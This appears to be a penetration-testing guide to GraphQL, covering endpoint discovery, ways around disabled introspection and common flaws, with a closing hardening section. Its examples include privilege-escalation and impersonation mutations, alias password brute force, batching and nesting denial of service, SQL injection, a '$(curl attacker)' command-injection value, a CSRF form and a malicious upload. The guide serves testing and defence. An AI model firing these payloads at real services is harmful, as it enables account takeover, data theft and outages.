# GraphQL Security

## Overview

GraphQL exposes a single, expressive endpoint where clients describe what they want and the server resolves it. Two consequences for security: the endpoint is rich (introspection alone enumerates the entire schema), and authorization needs to be enforced at every resolver — which is rarely done consistently.

## Endpoint Discovery

```
/graphql
/graphql/v1
/api/graphql
/v1/graphql
/query
/index.php?graphql
/altair, /graphiql, /playground   ← interactive consoles
```

```bash
# Quick probe
for p in /graphql /api/graphql /v1/graphql /query /graphiql /playground; do
  echo "=== $p ==="
  curl -s -o /dev/null -w "%{http_code}\n" -X POST https://target$p \
    -H "Content-Type: application/json" \
    -d '{"query":"{__typename}"}'
done
```

## Introspection

The first thing to try. If allowed, you get the full schema.

```bash
# Minimal query
curl -X POST https://target/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name}}}"}'

# Full introspection — use the standard introspection query
# (long, but every GraphQL client / scanner has it baked in)
graphql-scanner -u https://target/graphql --introspection
```

Output gives you: every type, every field, every mutation, every argument with type and description. It's the equivalent of finding `swagger.json` open.

## Introspection-Disabled Bypasses

When `__schema` returns errors, introspection is blocked. Try:

### Field Suggestions

By default, GraphQL servers return helpful "did you mean" errors:
```graphql
{ user(idd: 1) { id } }
# error: Field "idd" is not defined on type "Query". Did you mean "id" or "user"?
```

Iterate: `clarinetlabs/graphql-cop`, `dolevf/graphql-cop` automate this.

### Trailing Whitespace / Casing

Some servers block `__schema` literal but allow:
```graphql
{ __schema { types { name } } }     # blocked
{ __schema  { types { name } } }    # extra space — sometimes works
{ __SCHEMA { types { name } } }     # case
```

### POST vs GET

```bash
# Some block on POST but allow GET
curl "https://target/graphql?query={__schema{types{name}}}"
```

### Persisted Query Bypass

Some Apollo servers disable introspection on raw queries but allow it via persisted query hashes.

## Common Vulnerabilities

### Authorization Per Field

Resolvers often forget auth on individual fields.

```graphql
{
  user(id: 1) {
    id
    email
    passwordHash       # ← leaks
    apiKey             # ← leaks
    twoFactorSecret    # ← leaks
    role
    paymentMethods { last4 }
  }
}
```

Always probe every field of sensitive types.

### IDOR via Object Args

```graphql
{ user(id: "victim-id") { email apiKey } }
{ order(id: "1234") { customer { email } items { ... } } }
{ project(slug: "internal-stuff") { secrets { value } } }
```

If the object resolver doesn't check that the requester owns the object, IDOR.

### Mutation Privilege Escalation

```graphql
mutation { updateUser(id: "self", input: { role: "admin" }) { id } }
mutation { setUserRole(userId: "victim", role: "owner") { ok } }
mutation { transferOrgOwnership(orgId: "x", newOwnerId: "me") { ok } }
mutation { impersonate(userId: "1") { token } }
```

Look for any mutation involving roles, ownership, billing, or impersonation.

### Batching DoS

```json
[
  {"query": "query { __typename }"},
  {"query": "query { __typename }"},
  ...repeat 10000 times
]
```

Server processes all in one request — bypasses per-request rate limits.

### Nested Query DoS

```graphql
{
  posts {
    author {
      posts {
        author {
          posts {
            author { ... }     # exponential blowup
          }
        }
      }
    }
  }
}
```

Apollo's `graphql-depth-limit` plugin caps this. Without it, recursion can be deep.

### Aliasing Brute-Force

GraphQL aliases let you call the same field N times in one request.

```graphql
{
  a1: login(user: "admin", pass: "p1") { token }
  a2: login(user: "admin", pass: "p2") { token }
  a3: login(user: "admin", pass: "p3") { token }
  ...
  a1000: login(user: "admin", pass: "p1000") { token }
}
```

Brute-forces 1000 passwords in one HTTP request — bypasses naive rate limits.

### Injection via Query Variables

GraphQL queries call backend code that may construct SQL/NoSQL/LDAP/OS commands. Variables go into the same payload.

```graphql
mutation { searchUsers(filter: "'; DROP TABLE users--") { id } }
mutation { exportLog(filter: "$(curl attacker)") { ok } }
```

### CSRF on GraphQL

If POSTs accept `application/x-www-form-urlencoded` (some Apollo defaults), CSRF is in play.

```html
<form action="https://target/graphql" method="POST">
  <input name="query" value="mutation { deleteAccount }">
</form>
```

### File Upload via Multipart

Apollo supports `graphql-multipart-request-spec`. Test:
```bash
curl https://target/graphql \
  -F operations='{"query":"mutation($f: Upload!){upload(file:$f){ok}}","variables":{"f":null}}' \
  -F map='{"0":["variables.f"]}' \
  -F 0=@malicious.svg
```

## Tooling Workflow

In tester-harness:

```
1. graphql-scanner -u https://target/graphql        # introspection + common bugs
2. If introspection blocked: dolevf/graphql-cop or manual field-suggestion probing
3. http-intruder against discovered fields with payload lists
4. record_vulnerability for each finding
```

Other tools to know:
- **graphql-cop** — fast misconfiguration scanner
- **InQL** (Burp extension) — interactive
- **clairvoyance** — schema reconstruction when introspection is disabled
- **batchql** — batching/aliasing attacks

## Hardening (blue-side)

- Disable introspection in production (`introspection: false` in Apollo)
- Disable field suggestions (`maskedErrors`)
- Authorize at the resolver level on every field touching sensitive data
- `graphql-depth-limit` (≤ 5–7)
- `graphql-rate-limit-directive` per-field
- Disable batching or cap batch size
- CSRF protection on POSTs (custom header check)
- Input validation on all string args (parameterize SQL etc.)

## References

- OWASP GraphQL Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html
- HackTricks GraphQL: https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/graphql
- graphql-cop: https://github.com/dolevf/graphql-cop
- clairvoyance: https://github.com/nikitastupin/clairvoyance
